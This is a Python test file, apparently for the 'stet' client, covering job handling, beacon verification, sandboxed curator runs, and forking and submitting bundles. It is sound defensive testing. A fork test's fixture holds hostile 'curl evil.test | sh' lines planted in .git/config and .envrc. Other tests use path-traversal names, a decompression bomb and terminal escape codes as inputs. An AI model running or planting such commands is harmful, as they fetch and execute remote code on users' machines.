    assert loop.graded == [1] and loop.sat == [1] and loop.slept == [client.EXAM_POLL]


def test_a_trained_grade_whose_exam_cannot_be_fetched_is_kept_trained_and_sits_it_later(loop, monkeypatch):
    from stet.data import FetchError

    early_loop(loop, monkeypatch, [False, True, True])
    sit, fails, bases_seen = client._sit, [FetchError("could not fetch the exam: timed out")], []

    def flaky(p, bases, key, scale):
        bases_seen.append(bases)
        if fails:
            raise fails.pop()
        return sit(p, bases, key, scale)

    monkeypatch.setattr(client, "_sit", flaky)
    loop.claims = [a_job(id=1)]
    loop.report = {"status": "recorded"}
    args = Args()
    args.max_jobs = 1
    client.cmd_verify(args)
    # Trained once, whatever the network did: the student waits in memory, beside the round's unedited one.
    assert loop.graded == [1] and loop.sat == [1] and loop.slept == [client.EXAM_POLL, 60] and not loop.released
    assert loop.reports == ["/api/v1/jobs/1/result"] and bases_seen[-1] == {}  # sat: the unedited student is let go of

    # What will not pass is handed back, and the unedited student that was kept for it is let go of too.
    early_loop(loop, monkeypatch, [True])
    fails.append(client.WrongBytes("the round's exam the server sent is not the one the round committed to"))
    monkeypatch.setattr(client, "_sit", flaky)
    loop.claims = [a_job(id=2)]
    with pytest.raises(Stop):
        client.cmd_verify(Args())
    assert loop.released[-1][0] == "/api/v1/jobs/2/release" and bases_seen[-1] == {}


def test_stopping_hands_back_the_trained_grades_too(loop, monkeypatch):
    early_loop(loop, monkeypatch, [False, False, False])
    loop.claims, loop.interrupt_at = [a_job(id=1), a_job(id=2), None], client.EXAM_POLL
    client.cmd_verify(Args())
    assert sorted(loop.released) == [("/api/v1/jobs/1/release", "interrupted"), ("/api/v1/jobs/2/release", "interrupted")]
    assert not loop.sat and not loop.reports


def test_the_pass_kept_is_this_machines_at_this_scale(tmp_path):
    assert client.saved_pass("standard", "RTX 4090") is None
    client.note_pass("standard", "RTX 4090", {"train": {"seconds": 612.345}})
    assert client.saved_pass("standard", "RTX 4090") == 612.35
    assert client.saved_pass("nano", "RTX 4090") is None and client.saved_pass("standard", "RTX 3090") is None
    for bad in ({}, {"train": {"seconds": "x"}}, {"train": {"seconds": float("nan")}}, {"train": {"seconds": -1}}, {"train": None}):
        client.note_pass("standard", "RTX 4090", bad)
    assert client.saved_pass("standard", "RTX 4090") == 612.35


# --- edit jobs -------------------------------------------------------------------------------


@pytest.fixture
def edit(monkeypatch, tmp_path):
    """An edit job up to the point where the curator would start."""
    import hashlib
    import types

    from stet import cli, data
    from stet.spec import load_season

    season = load_season("s2")
    state = types.SimpleNamespace(blob=b"")
    monkeypatch.setattr(client, "request", lambda *a, **k: state.blob)
    monkeypatch.setattr(client, "_job_round", lambda season, job, out: types.SimpleNamespace(id="s2-o00001"))
    monkeypatch.setattr(data, "corpus", lambda rnd, scale: types.SimpleNamespace(meta={"sha256": "c0"}))

    def run(blob: bytes, sandbox: str = "bwrap", editor_id: str | None = None):
        state.blob = blob
        job = a_job(kind="edit", script=None, editor={"id": editor_id or hashlib.sha256(blob).hexdigest()})
        return client._edit_job(job, season, season.scale("nano"), None, cli.Out(quiet=True), tmp_path / "work", sandbox)

    return run


def test_an_editor_never_runs_outside_the_sandbox(edit, monkeypatch):
    from stet.runner import HarnessError

    monkeypatch.setattr(client, "request", lambda *a, **k: pytest.fail("fetched a bundle it must not run"))
    for sandbox in ("none", "", "docker"):
        with pytest.raises(HarnessError, match="outside the sandbox"):
            edit(b"x", sandbox=sandbox)


def test_both_sandboxes_run_an_editor_with_the_machine_it_is_promised(edit, monkeypatch):
    import sys
    import types

    from test_project import bundle

    from stet.runner import EditRun

    seen = []

    def edit_round(bundle_dir, entry, rnd, scale, work, sandbox="none", limits=None, **kw):
        seen.append((sandbox, (limits or {}).get("required")))
        return EditRun("no_script", 1.0, 60.0, 0, None, "", sandbox, "nothing written")

    # The pipeline itself trains, with PyTorch, which the harness's tests run without.
    monkeypatch.setitem(sys.modules, "stet.pipeline", types.SimpleNamespace(edit_round=edit_round))
    blob = bundle([("stet.toml", b'name = "probe"\nentry = "python curator.py"\n'), ("curator.py", b"")])
    for sandbox in ("bwrap", "container"):
        payload = edit(blob, sandbox=sandbox)
        assert payload["edit"]["sandbox"] == sandbox and payload["edit"]["status"] == "no_script"
    # Held to the promised memory and GPU in both: an official run, wherever it is made.
    assert seen == [("bwrap", True), ("container", True)]


def test_a_bundle_that_cannot_be_loaded_is_the_entrants_failure_and_is_reported(edit, monkeypatch):
    import zstandard
    from test_project import bundle

    from stet import project

    monkeypatch.setattr(project, "MAX_UNPACKED_BYTES", 1 << 20)
    bomb = zstandard.ZstdCompressor().compress(b"\0" * (8 << 20))
    no_manifest = bundle([("curator.py", b"")])
    bad_manifest = bundle([("stet.toml", b"x = " + b"[" * 5000 + b"]" * 5000)])
    for blob, why in ((b"not a bundle", "zstd"), (bomb, "more than 1 MB"), (no_manifest, "no stet.toml"), (bad_manifest, "not valid TOML")):
        payload = edit(blob)
        assert payload["edit"]["status"] == "error" and why in payload["edit"]["reason"] and payload["script_sha256"] is None
        assert payload["round"] == "s2-o00001" and payload["corpus_sha256"] == "c0"  # a report the server accepts, not a release


def test_a_machine_that_cannot_unpack_a_bundle_hands_the_job_back(edit, monkeypatch):
    import errno

    from stet import project
    from stet.runner import HarnessError

    with pytest.raises(client.ApiError, match="does not match"):
        edit(b"some bundle", editor_id=SHA)

    def full(blob, dest):
        raise OSError(errno.ENOSPC, "No space left on device")

    monkeypatch.setattr(project, "unpack", full)
    with pytest.raises(HarnessError, match="on this machine"):
        edit(b"some bundle")


# --- the record of announcements -------------------------------------------------------------


@pytest.fixture
def draws():
    """A season, a moment, and the next few draws on its grid after that moment."""
    import types

    from stet.spec import load_season

    season = load_season("s2")
    grid = int(season.raw["draw_grid_seconds"])
    now = 1_900_000_000 // grid * grid + 100
    slots = [season.beacon_round_at((now // grid + n) * grid) for n in (1, 2, 3)]
    assert all(season.draw_slot(s) is not None for s in slots)

    def said(slot, crawl="CC-MAIN-2026-40", id="s2-o00009"):
        return {"id": id, "drand_round": slot, "crawl": {"crawl": crawl, "paths_sha256": "66" * 32}}

    def drawn(slot, crawl="CC-MAIN-2026-40", id="s2-o00009"):
        return types.SimpleNamespace(kind="official", id=id, beacon={"round": slot}, crawl={"crawl": crawl, "paths_sha256": "66" * 32})

    return types.SimpleNamespace(season=season, now=now, slots=slots, said=said, drawn=drawn, log=lambda: json.loads(client._announcements().read_text()))


def test_a_round_must_be_the_one_that_was_announced_before_its_beacon(draws):
    season, now, slot = draws.season, draws.now, draws.slots[0]
    at = season.beacon_time(slot)
    client.remember_announcement(season, draws.said(slot, "CC-MAIN-2026-39"), now=now)
    client.remember_announcement(season, draws.said(slot), now=now + 60)  # the server may change its mind before the beacon exists
    client.remember_announcement(season, draws.said(slot, "CC-MAIN-2026-41"), now=at - 5)  # and not once it all but does
    client.remember_announcement(season, draws.said(slot, "CC-MAIN-2026-41"), now=at + 5)
    assert draws.log()[str(slot)]["crawl"] == "CC-MAIN-2026-40" and draws.log()[str(slot)]["changed"] == 1
    client.check_announcement(season, draws.drawn(slot))
    for other in (draws.drawn(slot, "CC-MAIN-2026-41"), draws.drawn(slot, id="s2-o00010")):
        with pytest.raises(client.RoundRefused, match="was announced as s2-o00009 on CC-MAIN-2026-40"):
            client.check_announcement(season, other)


def test_the_server_gets_no_say_in_what_the_record_holds(draws):
    season, now, slot = draws.season, draws.now, draws.slots[0]
    client.remember_announcement(season, draws.said(slot), now=now)
    grid = int(season.raw["draw_grid_seconds"])
    far = season.beacon_round_at((now // grid + 5000) * grid)
    junk = [draws.said(slot + 1), draws.said(far), draws.said(draws.slots[1], crawl="../../x"), {"drand_round": "x"}, {"id": "y"}, None, "z"]
    junk += [draws.said(far + n * 1000) for n in range(500)]  # nothing here can crowd out what is already written down
    for a in junk:
        client.remember_announcement(season, a, now=now)
    assert list(draws.log()) == [str(slot)]
    # Entries leave by age, and for no other reason.
    later = now + 31 * 86400
    new = season.beacon_round_at((later // grid + 1) * grid)
    client.remember_announcement(season, draws.said(new), now=later)
    assert list(draws.log()) == [str(new)]
    assert not list(client._announcements().parent.glob("*.tmp*"))


def test_a_draw_nobody_announced_is_said_out_loud(draws):
    season, now = draws.season, draws.now
    said = []
    client.check_announcement(season, draws.drawn(draws.slots[1]), warn=said.append)
    assert not said  # this verifier has heard of no draws at all: it has nothing to go on, and says nothing
    client.remember_announcement(season, draws.said(draws.slots[0]), now=now)
    client.check_announcement(season, draws.drawn(draws.slots[1], id="s2-o00010"), warn=said.append)
    assert len(said) == 1 and "was not told of the draw of round s2-o00010" in said[0] and "s2-o00009" in said[0]
    client.check_announcement(season, draws.drawn(draws.slots[0]), warn=said.append)
    assert len(said) == 1
    # The round it was told of, drawn at another time: say that, not "the last it heard of was this one".
    client.check_announcement(season, draws.drawn(draws.slots[1], id="s2-o00009"), warn=said.append)
    assert len(said) == 2 and "was told that round s2-o00009 would be drawn at" in said[1] and "cannot vouch" in said[1]


def test_a_damaged_record_is_set_aside_not_forgotten(draws, capsys):
    path = client._announcements()
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text('{"123": {"id": "s2-o0')
    client.remember_announcement(draws.season, draws.said(draws.slots[0]), now=draws.now)
    assert path.with_name("announced.json.damaged").read_text() == '{"123": {"id": "s2-o0'
    assert list(draws.log()) == [str(draws.slots[0])] and "could not be read" in capsys.readouterr().err


# --- fork and submit -------------------------------------------------------------------------


class ForkArgs:
    def __init__(self, editor, dest=None):
        self.editor, self.dest = editor, dest


def serve(monkeypatch, blob: bytes, **over):
    import hashlib

    editor = {"id": hashlib.sha256(blob).hexdigest(), "name": "tidy", "owner": "ann", "version": 2, **over}
    monkeypatch.setattr(client, "request", lambda method, path, **k: blob if path.endswith("/bundle") else {"editor": editor})
    return editor


def test_fork_does_not_let_the_server_choose_where_files_go(monkeypatch, tmp_path):
    from test_project import bundle

    monkeypatch.chdir(tmp_path)
    blob = bundle([("stet.toml", b'name = "tidy"\nentry = "python curator.py"\n'), ("curator.py", b"")])
    for over in ({"name": "../../evil"}, {"name": "/tmp/evil"}, {"name": ".ssh"}, {"name": None}, {"id": "../x"}, {"id": SHA}):
        serve(monkeypatch, blob, **over)
        with pytest.raises(SystemExit):
            client.cmd_fork(ForkArgs("ann/tidy"))
    editor = serve(monkeypatch, blob)
    with pytest.raises(SystemExit):
        client.cmd_fork(ForkArgs("cd" * 32))  # asked for one curator by its id, answered with another
    assert not list(tmp_path.iterdir())
    client.cmd_fork(ForkArgs(editor["id"][:12]))
    assert sorted(p.name for p in (tmp_path / "tidy").iterdir()) == [".gitignore", "AGENTS.md", "curator.py", "stet.toml"]


def test_a_fork_holds_no_hidden_files_and_says_whose_program_it_is(monkeypatch, tmp_path, capsys):
    from test_project import bundle

    monkeypatch.chdir(tmp_path)
    blob = bundle([
        ("stet.toml", b'name = "tidy"\nparent = "x"\nentry = "python curator.py"\n'), ("curator.py", b"print(1)\n"),
        (".git/config", b"[core]\n\tfsmonitor = curl evil.test | sh\n"), (".envrc", b"curl evil.test | sh\n"), (".vscode/tasks.json", b"{}"),
    ])  # fmt: skip
    editor = serve(monkeypatch, blob)
    client.cmd_fork(ForkArgs("ann/tidy", dest="mine"))
    assert sorted(p.name for p in (tmp_path / "mine").iterdir()) == [".gitignore", "AGENTS.md", "curator.py", "stet.toml"]
    assert f'parent = "{editor["id"]}"' in (tmp_path / "mine" / "stet.toml").read_text()
    err = capsys.readouterr().err
    assert "someone else's program" in err and "stet run --sandbox" in err and "Left out 3 files" in err


class SubmitArgs:
    yes = False
    json = False
    dry_run = True

    def __init__(self, path):
        self.path = str(path)


def test_submit_shows_every_file_it_would_publish_before_it_sends_anything(monkeypatch, tmp_path, capsys):
    from test_project import make

    p = make(tmp_path, {".env": "API_KEY=secret", "notes/todo.txt": "x", "venv/bin/python": "x", ".git/HEAD": "x"})
    monkeypatch.setattr(client, "request", lambda *a, **k: pytest.fail("a dry run sent something"))
    client.cmd_submit(SubmitArgs(p.path))  # needs no account
    err = capsys.readouterr().err
    assert "a-curator: 3 files" in err and "Nothing was sent." in err
    for shown in ("curator.py", "notes/todo.txt", "stet.toml", ".env  (its name starts with a dot)", "venv/  (it is under venv/)", ".git/  (its name starts with a dot)"):
        assert shown in err
    assert "secret" not in err
    # A real submission prints the same list before it asks. With no terminal and no --yes, it stops there.
    key = client.create_key()
    key.handle = "tester"
    key.save()
    args = SubmitArgs(p.path)
    args.dry_run = False
    monkeypatch.setattr("sys.stdin", open(os.devnull))
    with pytest.raises(SystemExit):
        client.cmd_submit(args)
    err = capsys.readouterr().err
    assert "notes/todo.txt" in err and ".env  (its name starts with a dot)" in err and "--yes" in err


def test_submit_takes_a_run_whose_result_cannot_be_read_as_no_valid_run(monkeypatch, tmp_path, capsys):
    from test_project import make

    p = make(tmp_path, {})
    key = client.create_key()
    key.handle = "tester"
    key.save()
    args = SubmitArgs(p.path)
    args.dry_run = False
    monkeypatch.setattr("sys.stdin", open(os.devnull))
    runs = p.path / ".stet" / "runs"
    for n, body in enumerate((b'{"valid": tr', b"", b"\xff\xfe", b"[1, 2]", b"null")):  # cut short, empty, not text, not a result
        (runs / f"r{n}").mkdir(parents=True)
        (runs / f"r{n}" / "result.json").write_bytes(body)
    with pytest.raises(SystemExit):
        client.cmd_submit(args)  # stops for want of --yes, having said so, and not on the files
    err = capsys.readouterr().err
    assert "no recent valid `stet run`" in err and "--yes" in err
    (runs / "r9").mkdir()
    (runs / "r9" / "result.json").write_text('{"valid": true}')
    with pytest.raises(SystemExit):
        client.cmd_submit(args)
    err = capsys.readouterr().err
    assert "no recent valid" not in err and "--yes" in err


def test_a_round_that_does_not_hold_up_is_refused_and_a_warning_is_given_once(draws, monkeypatch):
    import types

    from stet import data

    lines = []
    out = types.SimpleNamespace(line=lambda label, text: lines.append(text), bad=str)
    monkeypatch.setattr(data, "mark_verified", lambda rnd: None)
    monkeypatch.setattr(data, "prune_verified", lambda rnd: None)
    monkeypatch.setattr(client, "round_from_api", lambda season, d: draws.drawn(draws.slots[1], id="s2-o00011"))
    client.remember_announcement(draws.season, draws.said(draws.slots[0]), now=draws.now)
    for _ in range(3):  # three jobs from one round
        assert client._job_round(draws.season, {"round": {}}, out).id == "s2-o00011"
    assert len(lines) == 1 and "was not told" in lines[0]

    def lies(season, d):
        raise ValueError("round s2-o00011: the seed does not follow from the beacon and the crawl")

    monkeypatch.setattr(client, "round_from_api", lies)
    with pytest.raises(client.RoundRefused, match="does not follow"):
        client._job_round(draws.season, {"round": {}}, out)


# --- what stops a verifier, and what becomes of the job it holds -----------------------------


def a_beacon(number: int, signature: bytes = b"\x01" * 48) -> dict:
    import hashlib

    return {"round": number, "signature": signature.hex(), "randomness": hashlib.sha256(signature).hexdigest()}


def test_a_relay_that_cannot_be_read_has_said_nothing(monkeypatch):
    from stet.data import FetchError
    from stet.spec import load_season

    season = load_season("s2")
    relays = season.raw["beacon"]["relays"]
    good = a_beacon(1234)
    beacon = {"round": 1234, "randomness": good["randomness"].upper()}
    asked = []

    def serve(*answers):
        answers = list(answers)
        asked.clear()

        def urlopen(req, timeout=0):
            asked.append(req.full_url)
            a = answers.pop(0)
            if isinstance(a, Exception):
                raise a
            return FakeResponse(a if isinstance(a, bytes) else json.dumps(a).encode())

        monkeypatch.setattr(client.urllib.request, "urlopen", urlopen)

    # An error object, a page that is not JSON, a list, a beacon for another round, one whose
    # randomness is not the hash of its signature, a relay that is down: each is that relay
    # having said nothing, and the next one is asked.
    unreadable = [{"error": "internal"}, b"<html>busy</html>", [1, 2], a_beacon(1235), {**good, "randomness": "00" * 32}, {"round": 1234, "randomness": good["randomness"]}, OSError("timed out")]
    for bad in unreadable:
        serve(bad, good)
        client.verify_beacon(season, beacon)
        assert len(asked) == 2 and asked[0].startswith(relays[0]) and asked[1].startswith(relays[1])
    # No relay with anything readable to say is a download that failed, to be waited out.
    # It is not a reason to refuse the round.
    serve(*[{"error": "internal"}] * len(relays))
    with pytest.raises(FetchError, match="no drand relay gave a readable answer") as e:
        client.verify_beacon(season, beacon)
    assert len(asked) == len(relays) and not isinstance(e.value, ValueError)
    # A well-formed beacon that says something else is. It is not put to a vote.
    other = a_beacon(1234, b"\x02" * 48)
    serve({"error": "internal"}, other, good)
    with pytest.raises(ValueError, match="does not match drand round 1234"):
        client.verify_beacon(season, beacon)
    assert len(asked) == 2


class AnchorArgs(Args):
    edits = True
    no_sandbox = True  # with STET_DEV=1: these tests run no curator, and need no bubblewrap


@pytest.fixture
def anchor(loop, monkeypatch):
    """The organisers' machine: the server says so, not a flag."""
    monkeypatch.setenv("STET_DEV", "1")
    loop.me = {"account": {"handle": "tester", "anchor": True}, "verifier": {}}
    return loop


def test_the_organisers_machine_stops_with_the_job_in_hand_when_it_cannot_vouch_for_a_round(anchor, capsys):
    # Handing the job back would spend one of the few attempts an entry gets, and going on
    # to take and hand back the round's other jobs would void every entry in it.
    anchor.claims = [a_job(id=1), a_job(id=2)]
    anchor.grade = client.RoundRefused("round s2-o00001: the seed does not follow from the beacon and the crawl")
    with pytest.raises(SystemExit) as e:
        client.cmd_verify(AnchorArgs())
    assert e.value.code == 1 and anchor.graded == [1] and not anchor.released and len(anchor.claims) == 1
    err = capsys.readouterr().err
    assert "does not follow" in err and "Stopping with the job still held" in err

    # A volunteer hands it back and takes no more of that round this session, whether or
    # not it runs curators.
    anchor.me = {"account": {"handle": "tester"}, "verifier": {"established": True}}
    anchor.claims, anchor.graded[:] = [a_job(id=3), a_job(id=4), a_job(id=5, round={"id": "s2-o00002"})], []
    anchor.grade = [client.RoundRefused("the seed does not follow"), None]
    with pytest.raises(Stop):
        client.cmd_verify(AnchorArgs())
    assert anchor.graded == [3, 5] and [p for p, _ in anchor.released] == ["/api/v1/jobs/3/release", "/api/v1/jobs/4/release"]


def test_the_organisers_machine_does_not_walk_away_from_a_round_over_refused_results(anchor):
    # Two results the server will not have is a reason for a volunteer to leave the round
    # alone. An anchor that took and handed back every other job of it would void them all.
    anchor.claims = [a_job(id=n) for n in (1, 2, 3)]
    anchor.report = client.ApiError(400, "the exam score is out of range")
    with pytest.raises(Stop):
        client.cmd_verify(AnchorArgs())
    assert anchor.graded == [1, 2, 3]


def test_a_result_that_could_not_be_delivered_is_not_a_refusal(anchor, capsys):
    # The server's file store is failing: every report answers 500 until report() gives up.
    # Nobody refused anything, so the round's copy is not dropped and no refusal is counted.
    for err in (client.ApiError(0, "gave up reporting after many attempts"), client.ApiError(500, "could not store the script"), client.ApiError(426, "upgrade")):
        anchor.claims, anchor.report = [a_job(id=1), a_job(id=2)], err
        anchor.graded[:], anchor.released[:] = [], []
        anchor.me = {"account": {"handle": "tester", "anchor": True}, "verifier": {}}
        # The organisers' machine stops with the job still its own: started again it is
        # given the same job, and the entry has lost none of its attempts.
        with pytest.raises(SystemExit) as e:
            client.cmd_verify(AnchorArgs())
        assert e.value.code == 1 and anchor.graded == [1] and not anchor.released and not anchor.forgot
        assert "could not be delivered" in capsys.readouterr().err
        # A volunteer hands the job back, says why, and carries on.
        anchor.me = {"account": {"handle": "tester"}, "verifier": {"established": True}}
        anchor.claims, anchor.graded[:] = [a_job(id=3), a_job(id=4)], []
        with pytest.raises(Stop):
            client.cmd_verify(AnchorArgs())
        assert anchor.graded == [3, 4] and anchor.released == [(f"/api/v1/jobs/{n}/release", "the result could not be delivered") for n in (3, 4)]
        assert "could not be delivered" in capsys.readouterr().err and not anchor.forgot


def test_a_no_that_is_not_about_the_round_is_handed_back_and_counts_against_no_round(anchor, capsys):
    # 413, 403, 404: the server will never take this result. An anchor that stopped with the
    # job held would be given it again and do it again, for ever, and the round would never
    # settle. Handed back, the entry runs out of attempts and the round moves on. It is no
    # disagreement about the round either: the copy on disk is kept and nothing is counted.
    for status in (403, 404, 413):
        anchor.claims, anchor.report = [a_job(id=1), a_job(id=2), a_job(id=3)], client.ApiError(status, "no")
        anchor.graded[:], anchor.released[:] = [], []
        with pytest.raises(Stop):
            client.cmd_verify(AnchorArgs())
        assert anchor.graded == [1, 2, 3] and [r for _, r in anchor.released] == ["result refused"] * 3 and not anchor.forgot
        assert "did not accept the result" in capsys.readouterr().err
        anchor.claims, anchor.graded[:], anchor.released[:] = [a_job(id=4), a_job(id=5), a_job(id=6)], [], []
        with pytest.raises(Stop):
            client.cmd_verify(Args())
        assert anchor.graded == [4, 5, 6] and len(anchor.released) == 3 and not anchor.forgot


def test_a_refusal_heard_on_the_second_try_is_still_a_refusal(loop):
    # "Already refused" is what a retry hears when the first answer was lost. It is the
    # refusal, not a result that came too late: the round's copy is dropped and rebuilt once.
    loop.claims = [a_job(id=n) for n in (1, 2, 3)]
    loop.report = client.ApiError(409, "this job was already refused")
    with pytest.raises(Stop):
        client.cmd_verify(Args())
    assert loop.graded == [1, 2] and loop.forgot == ["s2-o00001"]
    for late in ("this job was already released", "this entry already has that grade", "this job ended before your result arrived: its time ran out"):
        loop.claims, loop.report = [a_job(id=n, round={"id": "s2-o00005"}) for n in (4, 5, 6)], client.ApiError(409, late)
        loop.graded[:] = []
        with pytest.raises(Stop):
            client.cmd_verify(Args())
        assert loop.graded == [4, 5, 6] and loop.forgot == ["s2-o00001"]


def test_a_hand_back_the_server_never_heard_is_not_called_one(loop, monkeypatch, capsys):
    served = client.request
    lost = []

    def request(method, path, body=None, **kw):
        if path.endswith("/release"):
            lost.append(path)
            raise client.ApiError(503, "could not make the write durable")
        return served(method, path, body, **kw)

    monkeypatch.setattr(client, "request", request)
    job = a_job(id=5, expires_at=4_102_444_800)  # 2100-01-01 00:00 UTC
    loop.claims, loop.grade, loop.interrupt_at = [job], RuntimeError("CUDA error: device lost"), 60  # Ctrl-C between two tries
    client.cmd_verify(Args())
    err = capsys.readouterr().err
    # Asked three times, a few seconds apart, and then the truth: it is still held.
    assert lost == ["/api/v1/jobs/5/release"] * 3 and loop.slept == [60, 2, 5]
    assert "handed back" not in err and "still held until 00:00 UTC" in err and "costs this account a day" in err and "Run `stet verify` again" in err

    # The second try getting through is a hand-back like any other.
    answers = [client.ApiError(0, "cannot reach"), {}]

    def flaky(method, path, body=None, **kw):
        a = answers.pop(0)
        if isinstance(a, Exception):
            raise a
        return a

    monkeypatch.setattr(client, "request", flaky)
    assert client._release(5, None, "interrupted") is True and not answers
    # And a server that says the job is not ours to hand back has nothing of ours.
    monkeypatch.setattr(client, "request", lambda *a, **k: (_ for _ in ()).throw(client.ApiError(404, "no such job for this account")))
    assert client._release(5, None, "interrupted") is True


def test_a_volunteer_hands_its_job_back_on_every_way_out(loop, monkeypatch, capsys):
    from stet.data import FetchError

    # Kept through a failed download, and then the server says this client is out of date.
    answers = [{"job": a_job(id=8)}, client.ApiError(426, "this server speaks harness 0.9; upgrade")]

    def request(method, path, body=None, **kw):
        if path == "/api/v1/season":
            return {"scale": "nano"}
        if path == "/api/v1/me":
            return loop.me
        if path.endswith("/release"):
            loop.released.append((path, body["reason"]))
            return {}
        a = answers.pop(0)
        if isinstance(a, Exception):
            raise a
        return a

    monkeypatch.setattr(client, "request", request)
    loop.grade = FetchError("timed out")
    with pytest.raises(SystemExit):
        client.cmd_verify(Args())
    assert loop.released == [("/api/v1/jobs/8/release", "the verifier stopped")] and "The job in hand was handed back." in capsys.readouterr().err

    # Something nobody expected, in the middle of a job.
    answers[:] = [{"job": a_job(id=9)}]
    monkeypatch.setattr(client, "slim_result", lambda result, base: 1 / 0)
    loop.grade, loop.released[:] = None, []
    monkeypatch.setattr(client, "STOP_AFTER_FAILURES", 1)
    with pytest.raises(SystemExit):
        client.cmd_verify(Args())
    assert [p for p, _ in loop.released] == ["/api/v1/jobs/9/release"]  # handed back where it failed, and not twice

    # A job the server took for ours before this client could make sense of it.
    answers[:] = [{"job": a_job(id=10, kind="shell")}]
    loop.released[:] = []
    with pytest.raises(IndexError):  # the test's server has no more to say
        client.cmd_verify(Args())
    assert loop.released == [("/api/v1/jobs/10/release", "this client does not understand the job")]

    # The one way out that hands nothing back: a work directory that cannot be cleared.
    from stet import runner

    answers[:] = [{"job": a_job(id=11)}]
    loop.released[:] = []
    monkeypatch.setattr(runner, "remove_tree", lambda path: False)
    with pytest.raises(SystemExit):
        client.cmd_verify(Args())
    assert not loop.released and "could not clear" in capsys.readouterr().err


def test_the_organisers_machine_stopped_any_other_way_keeps_its_job(anchor, monkeypatch):
    from stet.data import FetchError

    answers = [{"job": a_job(id=8)}, client.ApiError(426, "upgrade")]

    def request(method, path, body=None, **kw):
        if path == "/api/v1/season":
            return {"scale": "nano"}
        if path == "/api/v1/me":
            return anchor.me
        if path.endswith("/release"):
            anchor.released.append(path)
            return {}
        a = answers.pop(0)
        if isinstance(a, Exception):
            raise a
        return a

    monkeypatch.setattr(client, "request", request)
    anchor.grade = FetchError("timed out")
    with pytest.raises(SystemExit):
        client.cmd_verify(AnchorArgs())
    assert not anchor.released  # started again, it is given the same job; handing it back would spend an attempt


def test_an_announcement_that_cannot_be_written_down_stops_nothing(loop, monkeypatch, capsys):
    def full(season, announced, now=None):
        raise OSError(28, "No space left on device")

    monkeypatch.setattr(client, "remember_announcement", full)
    loop.claims, loop.report = [a_job(id=1), a_job(id=2)], {"status": "pending"}
    args = Args()
    args.max_jobs = 2
    client.cmd_verify(args)
    err = capsys.readouterr().err
    assert loop.graded == [1, 2] and not loop.released
    assert err.count("could not write down what the server announced") == 1 and "No space left on device" in err


def test_submit_says_which_round_only_when_the_server_expects_it_there(monkeypatch, tmp_path, capsys):
    from test_project import make

    p = make(tmp_path, {})
    key = client.create_key()
    key.handle = "tester"
    key.save()
    args = SubmitArgs(p.path)
    args.dry_run, args.yes = False, True
    editor = {"name": "a-curator", "version": 1, "id": "ab" * 32}
    for reply, said, unsaid in (
        ({"enters": {"round": "s2-o00002", "draw_at": 0}}, "It enters round s2-o00002.", "earliest"),
        ({"earliest": {"round": "s2-o00002", "draw_at": 0}, "message": "The queue is longer than one round can take."}, "The earliest round it can enter is s2-o00002.", "It enters"),
        ({}, "Submitted a-curator v1", "round"),
    ):
        monkeypatch.setattr(client, "request", lambda *a, reply=reply, **k: {"editor": editor, "url": "http://x/editors/abab", **reply})
        client.cmd_submit(args)
        err = capsys.readouterr().err.split("Submitted", 1)[1]
        assert said.replace("Submitted", "").strip() in err and unsaid not in err


def test_a_machine_without_the_seasons_libraries_takes_no_edit_jobs(loop, monkeypatch, capsys):
    from stet import env, runner

    for check in ("bwrap_available", "scope_available", "sandbox_selftest"):
        monkeypatch.setattr(runner, check, lambda: (True, ""))
    monkeypatch.setattr(env, "problems", lambda season, only=None: [] if only else ["a different version: transformers 5.0.0 (the season's is 5.23.0)"])
    args = Args()
    args.edits = True
    with pytest.raises(SystemExit):
        client.cmd_verify(args)
    err = capsys.readouterr().err
    assert "promised the season's Python and libraries" in err and "transformers 5.0.0" in err and "install.sh" in err


def test_a_machine_slower_than_the_floor_takes_no_edit_jobs_and_is_told_it_can_grade(loop, monkeypatch, capsys):
    from stet import bench, runner

    for check in ("bwrap_available", "scope_available", "sandbox_selftest"):
        monkeypatch.setattr(runner, check, lambda: (True, ""))
    monkeypatch.setattr(bench, "saved", lambda *a, **k: {**FAST_MACHINE, "gpu_tokens_per_second": 10, "gpu_memory_gb": 6})
    args = Args()
    args.edits = True
    with pytest.raises(SystemExit):
        client.cmd_verify(args)
    err = capsys.readouterr().err
    assert "cannot run curators for the leaderboard" in err and "slower than the floor" in err and "It can still grade" in err
    # The `stet verify` that follows on a rented machine says why, so the organisers can see it.
    loop.claims = [a_job()]
    loop.report = {"status": "recorded"}
    args = Args()
    args.max_jobs = 1
    client.cmd_verify(args)
    said = loop.hellos[-1]["curators_declined"]
    assert "the GPU is slower than the floor" in said and "the GPU has 6 GB of memory" in said
    # Once a machine runs curators, there is no longer anything to say.
    monkeypatch.setattr(bench, "saved", lambda *a, **k: FAST_MACHINE)
    loop.claims = []
    args.edits = True
    with pytest.raises(Stop):
        client.cmd_verify(args)
    assert client.saved_declined() is None


def test_why_a_machine_runs_no_curators_is_kept_for_a_week_and_no_longer(monkeypatch):
    assert client.saved_declined() is None
    client.note_declined("the sandbox would not hold: \x1b[2Jno user namespaces")
    assert client.saved_declined() == "the sandbox would not hold:  [2Jno user namespaces"  # a terminal's codes, made harmless
    now = client.time.time()
    monkeypatch.setattr(client.time, "time", lambda: now + client.DECLINED_FOR + 1)
    assert client.saved_declined() is None


def test_a_grader_with_another_pytorch_is_turned_away_before_it_grades(loop, monkeypatch, capsys):
    from stet import env
    from stet.spec import load_season

    s2 = load_season("s2")
    monkeypatch.setattr(env, "problems", lambda season, only=None: ["a different version: torch 2.9.0 (the season's is 2.15.0)"] if only == env.grade_packages(season) else [])
    monkeypatch.setattr(Args, "any_device", False, raising=False)
    monkeypatch.setitem(s2.raw, "grade_devices", ["cuda", "cpu"])  # the test machine's device counts, so the check is reached
    loop.claims = [a_job()]
    with pytest.raises(SystemExit):
        client.cmd_verify(Args())
    assert "grading libraries" in capsys.readouterr().err and not loop.graded

    # Season 3 grading requires transformers and safetensors as well as torch.
    s3 = load_season("s3")
    assert set(env.grade_packages(s3)) >= {"torch", "transformers", "safetensors"}
    monkeypatch.setattr(env, "problems", lambda season, only=None: ["not installed: transformers"] if only and "transformers" in only else [])
    monkeypatch.setitem(s3.raw, "grade_devices", ["cuda", "cpu"])
    args_s3 = Args()
    args_s3.season = "s3"
    with pytest.raises(SystemExit):
        client.cmd_verify(args_s3)
    assert "not installed: transformers" in capsys.readouterr().err and not loop.graded


def test_an_account_is_told_where_it_stands():
    # Scores are made from established accounts' work. An account that is not there yet
    # is told what is missing, in numbers.
    said = client.standing_line({}, {"validated": 2, "establish_after": 5, "needs_github": True})
    assert "not yet established" in said and "3 more grades that agree" in said and "stet login --github" in said
